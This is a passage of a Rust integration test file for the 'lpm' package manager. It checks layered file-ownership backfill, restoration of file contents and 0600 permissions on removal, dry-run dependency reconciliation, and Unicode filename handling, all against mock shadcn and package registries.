            st_mode["packages"]["d"]["files"][mp]["layer"].as_u64(),
            Some(4)
        );
        let mut by_layer: Vec<(u64, String)> = st_mode["packages"]
            .as_object()
            .unwrap()
            .iter()
            .map(|(k, v)| (v["files"][mp]["layer"].as_u64().unwrap(), k.clone()))
            .collect();
        by_layer.sort_by_key(|a| std::cmp::Reverse(a.0));
        for (_, pkg) in by_layer {
            lpm(&p_mode).args(["remove", &pkg]).assert().success();
        }
        assert_eq!(p_mode.read_file(mp), "// B\n");
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt as _;
            assert_eq!(
                std::fs::metadata(p_mode.path().join(mp))
                    .unwrap()
                    .permissions()
                    .mode()
                    & 0o777,
                0o600
            );
        }

        // 4b: Competing Pass 1 interior gaps (`p1@1..p4@8`) — shortest-gap-first
        // recovers exact 0-break, 0-displacement layers.
        let p_gaps = setup();
        p_gaps.write_file(mp, "// D\n");
        p_gaps.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "p1": make_cr("// A\n", Some(1)),
                    "z1": make_ow_mode(&p_gaps, "z1", "// A\n", "// D\n", None, 0o644),
                    "z2": make_ow_mode(&p_gaps, "z2", "// D\n", "// B\n", None, 0o644),
                    "p2": make_ow_mode(&p_gaps, "p2", "// B\n", "// C\n", Some(4), 0o644),
                    "a2": make_ow_mode(&p_gaps, "a2", "// C\n", "// B\n", None, 0o644),
                    "p3": make_ow_mode(&p_gaps, "p3", "// B\n", "// A\n", Some(6), 0o644),
                    "a0": make_ow_mode(&p_gaps, "a0", "// A\n", "// C\n", None, 0o644),
                    "p4": make_ow_mode(&p_gaps, "p4", "// C\n", "// D\n", Some(8), 0o644),
                }
            }))
            .unwrap(),
        );
        lpm(&p_gaps)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st_gaps: serde_json::Value =
            serde_json::from_str(&p_gaps.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st_gaps["packages"]["p1"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(
            st_gaps["packages"]["@t/top"]["files"][mp]["layer"].as_u64(),
            Some(9)
        );
        let mut ordered_gaps: Vec<(u64, String)> = st_gaps["packages"]
            .as_object()
            .unwrap()
            .iter()
            .map(|(k, v)| (v["files"][mp]["layer"].as_u64().unwrap(), k.clone()))
            .collect();
        ordered_gaps.sort_by_key(|a| std::cmp::Reverse(a.0));
        for (_, pkg) in ordered_gaps {
            lpm(&p_gaps).args(["remove", &pkg]).assert().success();
        }
        assert!(!p_gaps.path().join(mp).exists());

        // 4c: 3-hop live tail returning to pinned-gap digest (`C`) keeps pure
        // `Create(C)` co-owners merged at L1 and shadcn top co-owner at L5.
        let p_tail = setup();
        p_tail.write_file(mp, "// C\n");
        let mut p6_rec = make_cr("// C\n", None);
        p6_rec["source"] = json!({"kind":"shadcn","url":"https://example.test/r/p6.json","itemDigest":"d","itemName":"p6"});
        p_tail.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "pkg1": make_cr("// C\n", None),
                    "pkg2": make_cr("// C\n", None),
                    "p1": make_ow_mode(&p_tail, "p1", "// C\n", "// D\n", Some(2), 0o644),
                    "u1": make_ow_mode(&p_tail, "u1", "// D\n", "// X\n", None, 0o644),
                    "u2": make_ow_mode(&p_tail, "u2", "// X\n", "// B\n", None, 0o644),
                    "u3": make_ow_mode(&p_tail, "u3", "// B\n", "// C\n", None, 0o644),
                    "@t/p6": p6_rec,
                }
            }))
            .unwrap(),
        );
        lpm(&p_tail)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st_tail: serde_json::Value =
            serde_json::from_str(&p_tail.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st_tail["packages"]["pkg1"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(
            st_tail["packages"]["pkg2"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(
            st_tail["packages"]["p1"]["files"][mp]["layer"].as_u64(),
            Some(2)
        );
        assert_eq!(
            st_tail["packages"]["u3"]["files"][mp]["layer"].as_u64(),
            Some(5)
        );
        assert_eq!(
            st_tail["packages"]["@t/p6"]["files"][mp]["layer"].as_u64(),
            Some(5)
        );
        // Same 3-hop tail with an overwrite prefix `p0(X->C)` below `p1@2(C->D)`:
        // `@t/p6` must co-own `u3` at L5 instead of burying itself below `p0`.
        let p_tail_ow = setup();
        p_tail_ow.write_file(mp, "// C\n");
        let mut p6_ow = make_cr("// C\n", None);
        p6_ow["source"] = json!({"kind":"shadcn","url":"https://example.test/r/p6.json","itemDigest":"d","itemName":"p6"});
        p_tail_ow.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "p0": make_ow_mode(&p_tail_ow, "p0", "// ORIG\n", "// C\n", None, 0o644),
                    "p1": make_ow_mode(&p_tail_ow, "p1", "// C\n", "// D\n", Some(2), 0o644),
                    "u1": make_ow_mode(&p_tail_ow, "u1", "// D\n", "// X\n", None, 0o644),
                    "u2": make_ow_mode(&p_tail_ow, "u2", "// X\n", "// B\n", None, 0o644),
                    "u3": make_ow_mode(&p_tail_ow, "u3", "// B\n", "// C\n", None, 0o644),
                    "@t/p6": p6_ow,
                }
            }))
            .unwrap(),
        );
        lpm(&p_tail_ow)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st_tail_ow: serde_json::Value =
            serde_json::from_str(&p_tail_ow.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st_tail_ow["packages"]["p0"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(
            st_tail_ow["packages"]["p1"]["files"][mp]["layer"].as_u64(),
            Some(2)
        );
        assert_eq!(
            st_tail_ow["packages"]["u3"]["files"][mp]["layer"].as_u64(),
            Some(5)
        );
        assert_eq!(
            st_tail_ow["packages"]["@t/p6"]["files"][mp]["layer"].as_u64(),
            Some(5)
        );

        // 4d: Unlayered `0600` self-overwrite splices below pinned `D->D @ 2`.
        let p_self = setup();
        p_self.write_file(mp, "// D\n");
        p_self.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "low": make_ow_mode(&p_self, "low", "// D\n", "// D\n", None, 0o600),
                    "pin": make_ow_mode(&p_self, "pin", "// D\n", "// D\n", Some(2), 0o644),
                }
            }))
            .unwrap(),
        );
        lpm(&p_self)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st_self: serde_json::Value =
            serde_json::from_str(&p_self.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st_self["packages"]["low"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(
            st_self["packages"]["pin"]["files"][mp]["layer"].as_u64(),
            Some(2)
        );

        // 4e: Scale guard for `non_tail_reached` O(V+E): 1 pinned `U->P`,
        // 2,000 `P->A`, 2,000 `A->D`, disk `D` finishes well under 5s.
        let p_scale = setup();
        p_scale.write_file(mp, "// D\n");
        let mut pkgs = serde_json::Map::new();
        pkgs.insert(
            "pin".to_string(),
            json!({
                "version": "1.0.0",
                "files": { mp: {"digest": sha("// P\n"), "action": "overwrite", "originalDigest": sha("// U\n"), "layer": 1} }
            }),
        );
        let dig_p = sha("// P\n");
        let dig_a = sha("// A\n");
        let dig_d = sha("// D\n");
        for i in 0..2000 {
            pkgs.insert(
                format!("pa-{i:04}"),
                json!({
                    "version": "1.0.0",
                    "files": { mp: {"digest": dig_a, "action": "overwrite", "originalDigest": dig_p} }
                }),
            );
            pkgs.insert(
                format!("ad-{i:04}"),
                json!({
                    "version": "1.0.0",
                    "files": { mp: {"digest": dig_d, "action": "overwrite", "originalDigest": dig_a} }
                }),
            );
        }
        p_scale.write_file(
            "lpm-sources.json",
            &serde_json::to_string(&json!({"schemaVersion": 4, "packages": pkgs})).unwrap(),
        );
        let t0 = std::time::Instant::now();
        lpm(&p_scale)
            .args([
                "add",
                "@t/top",
                "--force",
                "--dry-run",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        assert!(
            t0.elapsed().as_secs_f64() < 5.0,
            "backfill took too long on 4,001-owner fan-in: {:?}",
            t0.elapsed()
        );
    }
}

#[tokio::test]
async fn shadcn_dotless_i_dry_run_dep_yield_and_mixed_cycle_backfill() {
    use wiremock::matchers::{method, path};
    use wiremock::{Mock, MockServer, ResponseTemplate};

    let shadcn_server = MockServer::start().await;
    let lpm_mock = MockRegistry::start().await;

    for (route, body) in [
        (
            "/r/top.json",
            json!({
                "name": "top",
                "type": "registry:ui",
                "files": [{"path": "ui/shared.tsx", "type": "registry:ui", "content": "// TOP\n"}]
            }),
        ),
        (
            "/r/dotless-i.json",
            json!({
                "name": "dotless-i",
                "type": "registry:ui",
                "files": [{"path": "ui/\u{0131}.tsx", "type": "registry:ui", "content": "// DOTLESS\n"}]
            }),
        ),
        (
            "/r/parent-wants-rt.json",
            json!({
                "name": "parent-wants-rt",
                "type": "registry:ui",
                "dependencies": ["clsx"],
                "files": [{"path": "ui/parent.tsx", "type": "registry:ui", "content": "// PARENT\n"}]
            }),
        ),
        (
            "/r/item-a.json",
            json!({
                "name": "item-a",
                "type": "registry:ui",
                "files": [{"path": "ui/item-a.tsx", "type": "registry:ui", "content": "// ITEM-A\n"}]
            }),
        ),
        (
            "/r/item-b.json",
            json!({
                "name": "item-b",
                "type": "registry:ui",
                "dependencies": ["clsx"],
                "files": [{"path": "ui/item-b.tsx", "type": "registry:ui", "content": "// ITEM-B\n"}]
            }),
        ),
    ] {
        Mock::given(method("GET"))
            .and(path(route))
            .respond_with(ResponseTemplate::new(200).set_body_json(body))
            .mount(&shadcn_server)
            .await;
    }

    for (name, ver, dest, body) in [
        ("native-ascii-i", "1.0.0", "I.tsx", "// ASCII-I\n"),
        ("native-b", "2.0.0", "other.tsx", "// B-OTHER\n"),
    ] {
        let cfg = serde_json::to_vec(&json!({
            "ecosystem": "js",
            "files": [{"src": dest}]
        }))
        .unwrap();
        let tgz = crate::support::mock_registry::make_tarball_with_files(
            name,
            ver,
            &[("lpm.config.json", &cfg), (dest, body.as_bytes())],
        );
        lpm_mock
            .with_package_metadata_and_tarballs(
                name,
                json!({
                    "name": name,
                    "dist-tags": {"latest": ver},
                    "versions": {
                        ver: {
                            "name": name,
                            "version": ver,
                            "dist": {
                                "tarball": lpm_mock.tarball_url(name, ver),
                                "integrity": crate::support::mock_registry::compute_integrity(&tgz)
                            }
                        }
                    }
                }),
                &[(ver, tgz)],
            )
            .await;
    }

    let setup = || {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0","dependencies":{}}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p
    };
    let mp = "src/components/ui/shared.tsx";
    let sha = |body: &str| {
        use sha2::{Digest as _, Sha256};
        format!("sha256-{}", hex::encode(Sha256::digest(body.as_bytes())))
    };
    let backup_rel = |pkg: &str, rel: &str| -> String {
        use sha2::{Digest as _, Sha256};
        let mut h = Sha256::new();
        h.update(pkg.as_bytes());
        h.update(b"\0");
        h.update(rel.as_bytes());
        format!(
            ".lpm/added-source-backups/{}.bak",
            hex::encode(h.finalize())
        )
    };
    let make_ow_mode =
        |p: &TempProject, pkg: &str, bak: &str, inst: &str, layer: Option<u64>, mode: u32| {
            let bak_rel = backup_rel(pkg, mp);
            p.write_file(&bak_rel, bak);
            let mut f = json!({
                "source": "shared.tsx",
                "digest": sha(inst),
                "action": "overwrite",
                "originalDigest": sha(bak),
                "originalMode": mode,
            });
            if let Some(l) = layer {
                f["layer"] = json!(l);
            }
            json!({ "version": "1.0.0", "files": { mp: f } })
        };
    let make_cr = |inst: &str, layer: Option<u64>| {
        let mut f = json!({
            "source": "shared.tsx",
            "digest": sha(inst),
            "action": "create",
        });
        if let Some(l) = layer {
            f["layer"] = json!(l);
        }
        json!({ "version": "1.0.0", "files": { mp: f } })
    };
    let make_shadcn = |mut rec: serde_json::Value, name: &str| {
        rec["source"] = json!({
            "kind": "shadcn",
            "url": format!("{}/r/{name}.json", shadcn_server.uri()),
            "itemDigest": "old",
            "itemName": name
        });
        rec
    };

    // Part 1: Dry-run keeps distinct dotless `ı.tsx` and ASCII `I.tsx` separate.
    {
        let p = setup();
        let dry_out = crate::support::lpm_with_registry(&p, &lpm_mock.url())
            .args([
                "add",
                "@t/dotless-i",
                "native-ascii-i@1.0.0",
                "--path",
                "src/components/ui",
                "--dry-run",
                "--json",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success()
            .get_output()
            .stdout
            .clone();
        let dry_json: serde_json::Value = serde_json::from_slice(&dry_out).unwrap();
        assert_eq!(dry_json["items"][0]["files"][0]["action"], "create");
        assert_eq!(dry_json["items"][1]["files"][0]["action"], "create");
    }

    // Part 2: Dry-run dependency reconciliation parity (user-edited spec clears
    // `inserted`, per-item dep filtering, and `YieldToProject` removal preview).
    {
        // 2a: User bumped `dependencies.clsx` to `^2.0.0` (while `@t/parent-wants-rt`
        // recorded `^1.0.0` inserted:true and `@t/orphan` owns `devDependencies.clsx: ^1.5.0`).
        let p_edit = setup();
        p_edit.write_file(
            "package.json",
            r#"{"name":"app","version":"1.0.0","dependencies":{"clsx":"^2.0.0"},"devDependencies":{"clsx":"^1.5.0"}}"#,
        );
        p_edit.write_file(mp, "// SHARED\n");
        let mut parent = make_shadcn(json!({"version": "old", "files": {}}), "parent-wants-rt");
        parent["dependencies"] =
            json!({"clsx": {"spec": "^1.0.0", "section": "dependencies", "inserted": true}});
        let mut orphan = make_shadcn(make_cr("// SHARED\n", Some(1)), "orphan-only");
        orphan["transitive"] = json!(true);
        orphan["requiredBy"] = json!(["@t/parent-wants-rt"]);
        orphan["dependencies"] =
            json!({"clsx": {"spec": "^1.5.0", "section": "devDependencies", "inserted": true}});
        p_edit.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "@t/parent-wants-rt": parent,
                    "@t/orphan-only": orphan,
                    "native-b": make_cr("// SHARED\n", Some(1)),
                }
            }))
            .unwrap(),
        );
        let dry_edit = crate::support::lpm_with_registry(&p_edit, &lpm_mock.url())
            .args([
                "add",
                "@t/parent-wants-rt",
                "native-b@2.0.0",
                "--path",
                "src/components/ui",
                "--dry-run",
                "--json",
                "--yes",
                "--no-skills",
            ])
            .assert()
            .success()
            .get_output()
            .stdout
            .clone();
        let dry_edit_json: serde_json::Value = serde_json::from_slice(&dry_edit).unwrap();
        assert_eq!(
            dry_edit_json["items"][1]["stale_files"][0]["action"].as_str(),
            Some("preserve")
        );

        // 2b: `@t/item-a` drops `clsx` while `@t/item-b` adds `clsx` (runtime):
        // `@t/item-a` must NOT retain stale `devDependencies.clsx: ^1.0.0`.
        let p_drop = setup();
        p_drop.write_file(
            "package.json",
            r#"{"name":"app","version":"1.0.0","dependencies":{"clsx":"^2.0.0"},"devDependencies":{"clsx":"^1.0.0"}}"#,
        );
        p_drop.write_file(mp, "// SHARED\n");
        let mut item_a = make_shadcn(json!({"version": "old", "files": {}}), "item-a");
        item_a["dependencies"] =
            json!({"clsx": {"spec": "^1.0.0", "section": "devDependencies", "inserted": false}});
        let mut orphan_d = make_shadcn(make_cr("// SHARED\n", Some(1)), "orphan-only");
        orphan_d["transitive"] = json!(true);
        orphan_d["requiredBy"] = json!(["@t/item-a"]);
        orphan_d["dependencies"] =
            json!({"clsx": {"spec": "^1.0.0", "section": "devDependencies", "inserted": true}});
        p_drop.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "@t/item-a": item_a,
                    "@t/orphan-only": orphan_d,
                    "native-b": make_cr("// SHARED\n", Some(1)),
                }
            }))
            .unwrap(),
        );
        let dry_drop = crate::support::lpm_with_registry(&p_drop, &lpm_mock.url())
            .args([
                "add",
                "@t/item-a",
                "@t/item-b",
                "native-b@2.0.0",
                "--path",
                "src/components/ui",
                "--dry-run",
                "--json",
                "--yes",
                "--no-skills",
            ])
            .assert()
            .success()
            .get_output()
            .stdout
            .clone();
        let dry_drop_json: serde_json::Value = serde_json::from_slice(&dry_drop).unwrap();
        assert_eq!(
            dry_drop_json["items"][2]["stale_files"][0]["action"].as_str(),
            Some("preserve")
        );

        // 2c: `YieldToProject` emits `dependencies_removed` in `--dry-run --json`.
        let p_yield = setup();
        p_yield.write_file(
            "package.json",
            r#"{"name":"app","version":"1.0.0","dependencies":{"clsx":"^2.0.0"},"devDependencies":{"clsx":"^1.0.0"}}"#,
        );
        let mut item_rt = make_shadcn(json!({"version": "old", "files": {}}), "parent-wants-rt");
        item_rt["dependencies"] =
            json!({"clsx": {"spec": "^1.0.0", "section": "devDependencies", "inserted": true}});
        p_yield.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "@t/parent-wants-rt": item_rt,
                }
            }))
            .unwrap(),
        );
        let dry_yield = lpm(&p_yield)
            .args([
                "add",
                "@t/parent-wants-rt",
                "--dry-run",
                "--json",
                "--yes",
                "--no-skills",
            ])
            .assert()
            .success()
            .get_output()
            .stdout
            .clone();
        let dry_yield_json: serde_json::Value = serde_json::from_slice(&dry_yield).unwrap();
        assert_eq!(
            dry_yield_json["dependencies_removed"][0]["name"].as_str(),
            Some("clsx")
        );
        assert_eq!(
            dry_yield_json["dependencies_removed"][0]["section"].as_str(),
            Some("devDependencies")
        );
    }

    // Part 3: Mixed-layer backfill edge cases (pinned cycles, live-tail shadcn
    // `Create(X)`, pinned-gap demand vs supply, merged native creates, and 0600 modes).
    {
        // 3a: Pinned cycle does not hoist Layer-1 shadcn `Create`.
        let p_pc1 = setup();
        p_pc1.write_file(mp, "// D\n");
        p_pc1.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "@t/orig": make_shadcn(make_cr("// D\n", None), "orig"),
                    "p2": make_ow_mode(&p_pc1, "p2", "// D\n", "// C\n", Some(2), 0o644),
                    "p3": make_ow_mode(&p_pc1, "p3", "// C\n", "// D\n", Some(3), 0o644),
                }
            }))
            .unwrap(),
        );
        lpm(&p_pc1)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st_pc1: serde_json::Value =
            serde_json::from_str(&p_pc1.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st_pc1["packages"]["@t/orig"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(
            st_pc1["packages"]["p2"]["files"][mp]["layer"].as_u64(),
            Some(2)
        );
        assert_eq!(
            st_pc1["packages"]["p3"]["files"][mp]["layer"].as_u64(),
            Some(3)
        );

        let p_pc2 = setup();
        p_pc2.write_file(mp, "// D\n");
        p_pc2.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "@t/c": make_shadcn(make_cr("// A\n", None), "c"),
                    "@t/p2": make_shadcn(make_ow_mode(&p_pc2, "@t/p2", "// A\n", "// D\n", Some(2), 0o644), "p2"),
                    "@t/p3": make_shadcn(make_ow_mode(&p_pc2, "@t/p3", "// D\n", "// A\n", Some(3), 0o644), "p3"),
                    "n": make_ow_mode(&p_pc2, "n", "// A\n", "// D\n", None, 0o644),
                }
            }))
            .unwrap(),
        );
        lpm(&p_pc2)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st_pc2: serde_json::Value =
            serde_json::from_str(&p_pc2.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st_pc2["packages"]["@t/c"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(
            st_pc2["packages"]["@t/p2"]["files"][mp]["layer"].as_u64(),
            Some(2)
        );
        assert_eq!(
            st_pc2["packages"]["@t/p3"]["files"][mp]["layer"].as_u64(),
            Some(3)
        );
        assert_eq!(
            st_pc2["packages"]["n"]["files"][mp]["layer"].as_u64(),
            Some(4)
        );

        // 3b: Live-tail shadcn `Create(X)` does not poison `non_tail_reached`.
        let p_sx = setup();
        p_sx.write_file(mp, "// D\n");
        p_sx.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "p0": make_ow_mode(&p_sx, "p0", "// ORIG\n", "// D\n", None, 0o644),
                    "p1": make_ow_mode(&p_sx, "p1", "// D\n", "// C\n", Some(2), 0o644),
                    "u1": make_ow_mode(&p_sx, "u1", "// C\n", "// X\n", None, 0o644),
                    "@t/s1": make_shadcn(make_cr("// X\n", None), "s1"),
                    "u2": make_ow_mode(&p_sx, "u2", "// X\n", "// D\n", None, 0o644),
                    "@t/s2": make_shadcn(make_cr("// D\n", None), "s2"),
                }
            }))
            .unwrap(),
        );
        lpm(&p_sx)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st_sx: serde_json::Value =
            serde_json::from_str(&p_sx.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st_sx["packages"]["p0"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(
            st_sx["packages"]["p1"]["files"][mp]["layer"].as_u64(),
            Some(2)
        );
        assert_eq!(
            st_sx["packages"]["u1"]["files"][mp]["layer"].as_u64(),
            Some(3)
        );
        assert_eq!(
            st_sx["packages"]["@t/s1"]["files"][mp]["layer"].as_u64(),
            Some(3)
        );
        assert_eq!(
            st_sx["packages"]["u2"]["files"][mp]["layer"].as_u64(),
            Some(4)
        );
        assert_eq!(
            st_sx["packages"]["@t/s2"]["files"][mp]["layer"].as_u64(),
            Some(4)
        );

        // 3c: Consumed `p0@1` does not count as supply for `p2@4`'s gap.
        let p_mid = setup();
        p_mid.write_file(mp, "// C\n");
        p_mid.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "p0": make_cr("// C\n", Some(1)),
                    "p1": make_ow_mode(&p_mid, "p1", "// C\n", "// Z\n", Some(2), 0o644),
                    "@t/mid": make_shadcn(make_cr("// C\n", None), "mid"),
                    "p2": make_ow_mode(&p_mid, "p2", "// C\n", "// D\n", Some(4), 0o644),
                    "u1": make_ow_mode(&p_mid, "u1", "// D\n", "// X\n", None, 0o644),
                    "u2": make_ow_mode(&p_mid, "u2", "// X\n", "// B\n", None, 0o644),
                    "u3": make_ow_mode(&p_mid, "u3", "// B\n", "// C\n", None, 0o644),
                }
            }))
            .unwrap(),
        );
        lpm(&p_mid)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st_mid: serde_json::Value =
            serde_json::from_str(&p_mid.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st_mid["packages"]["@t/mid"]["files"][mp]["layer"].as_u64(),
            Some(3)
        );
        assert_eq!(
            st_mid["packages"]["p2"]["files"][mp]["layer"].as_u64(),
            Some(4)
        );

        // 3d: Surplus live tail `B->A` keeps native `Create(A)` co-owners merged.
        let p_merge = setup();
        p_merge.write_file(mp, "// A\n");
        p_merge.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "@t/p1": make_shadcn(make_cr("// B\n", Some(1)), "p1"),
                    "n1": make_ow_mode(&p_merge, "n1", "// B\n", "// A\n", None, 0o644),
                    "p3": make_ow_mode(&p_merge, "p3", "// A\n", "// C\n", Some(3), 0o644),
                    "@t/p4": make_shadcn(make_ow_mode(&p_merge, "@t/p4", "// C\n", "// A\n", Some(4), 0o644), "p4"),
                    "n2": make_ow_mode(&p_merge, "n2", "// A\n", "// B\n", None, 0o644),
                    "n3": make_ow_mode(&p_merge, "n3", "// B\n", "// A\n", None, 0o644),
                    "c1": make_cr("// A\n", None),
                    "c2": make_cr("// A\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p_merge)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st_merge: serde_json::Value =
            serde_json::from_str(&p_merge.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st_merge["packages"]["c1"]["files"][mp]["layer"].as_u64(),
            st_merge["packages"]["c2"]["files"][mp]["layer"].as_u64(),
            "native Create(A) co-owners must stay merged: {st_merge}"
        );

        // 3e: 9-owner mixed history (`A->D->C->D->C->A->D->A->B->D`, `f@6`, `g@7`,
        // `a` holding `0600`) restores `A` at `0600` after removing all owners.
        let p_9 = setup();
        p_9.write_file(mp, "// D\n");
        p_9.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "a": make_ow_mode(&p_9, "a", "// A\n", "// D\n", None, 0o600),
                    "b": make_ow_mode(&p_9, "b", "// D\n", "// C\n", None, 0o644),
                    "c": make_ow_mode(&p_9, "c", "// C\n", "// D\n", None, 0o644),
                    "d": make_ow_mode(&p_9, "d", "// D\n", "// C\n", None, 0o644),
                    "e": make_ow_mode(&p_9, "e", "// C\n", "// A\n", None, 0o644),
                    "f": make_ow_mode(&p_9, "f", "// A\n", "// D\n", Some(6), 0o644),
                    "g": make_ow_mode(&p_9, "g", "// D\n", "// A\n", Some(7), 0o644),
                    "h": make_ow_mode(&p_9, "h", "// A\n", "// B\n", None, 0o644),
                    "i": make_ow_mode(&p_9, "i", "// B\n", "// D\n", None, 0o644),
                }
            }))
            .unwrap(),
        );
        lpm(&p_9)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st_9: serde_json::Value =
            serde_json::from_str(&p_9.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st_9["packages"]["a"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(
            st_9["packages"]["f"]["files"][mp]["layer"].as_u64(),
            Some(6)
        );
        assert_eq!(
            st_9["packages"]["g"]["files"][mp]["layer"].as_u64(),
            Some(7)
        );
        let mut by_l9: Vec<(u64, String)> = st_9["packages"]
            .as_object()
            .unwrap()
            .iter()
            .map(|(k, v)| (v["files"][mp]["layer"].as_u64().unwrap(), k.clone()))
            .collect();
        by_l9.sort_by_key(|a| std::cmp::Reverse(a.0));
        for (_, pkg) in by_l9 {
            lpm(&p_9).args(["remove", &pkg]).assert().success();
        }
        assert_eq!(p_9.read_file(mp), "// A\n");
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt as _;
            assert_eq!(
                std::fs::metadata(p_9.path().join(mp))
                    .unwrap()
                    .permissions()
                    .mode()
                    & 0o777,
                0o600
            );
        }

        // 3f: 5-owner mixed cycle with self-loop (`pkg-3: V0->V2 0600`, `pkg-4: V2->V2`,
        // `pkg-0@3: V2->V0`, `pkg-1: V0->V1`, `pkg-2: V1->V2`) restores `V0` at `0600`.
        let p_5 = setup();
        p_5.write_file(mp, "// V2\n");
        p_5.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "pkg-3": make_ow_mode(&p_5, "pkg-3", "// V0\n", "// V2\n", None, 0o600),
                    "pkg-4": make_ow_mode(&p_5, "pkg-4", "// V2\n", "// V2\n", None, 0o644),
                    "pkg-0": make_ow_mode(&p_5, "pkg-0", "// V2\n", "// V0\n", Some(3), 0o644),
                    "pkg-1": make_ow_mode(&p_5, "pkg-1", "// V0\n", "// V1\n", None, 0o644),
                    "pkg-2": make_ow_mode(&p_5, "pkg-2", "// V1\n", "// V2\n", None, 0o644),
                }
            }))
            .unwrap(),
        );
        lpm(&p_5)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st_5: serde_json::Value =
            serde_json::from_str(&p_5.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st_5["packages"]["pkg-3"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        let mut by_l5: Vec<(u64, String)> = st_5["packages"]
            .as_object()
            .unwrap()
            .iter()
            .map(|(k, v)| (v["files"][mp]["layer"].as_u64().unwrap(), k.clone()))
            .collect();
        by_l5.sort_by_key(|a| std::cmp::Reverse(a.0));
        for (_, pkg) in by_l5 {
            lpm(&p_5).args(["remove", &pkg]).assert().success();
        }
        assert_eq!(p_5.read_file(mp), "// V0\n");
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt as _;
            assert_eq!(
                std::fs::metadata(p_5.path().join(mp))
                    .unwrap()
                    .permissions()
                    .mode()
                    & 0o777,
                0o600
            );
        }
    }
}

#[tokio::test]
async fn post_ordering_create_and_self_loop_backfill_dep_reconcile_and_missing_unicode_alias_parity()
 {
    let shadcn_server = MockServer::start().await;
    let lpm_mock = crate::support::mock_registry::MockRegistry::start().await;

    for (route, body) in [
        (
            "/r/top.json",
            json!({
                "name": "top",
                "type": "registry:ui",
                "files": [{"path": "ui/shared.tsx", "type": "registry:ui", "content": "// TOP\n"}]
            }),
        ),
        (
            "/r/wants-rt.json",
            json!({
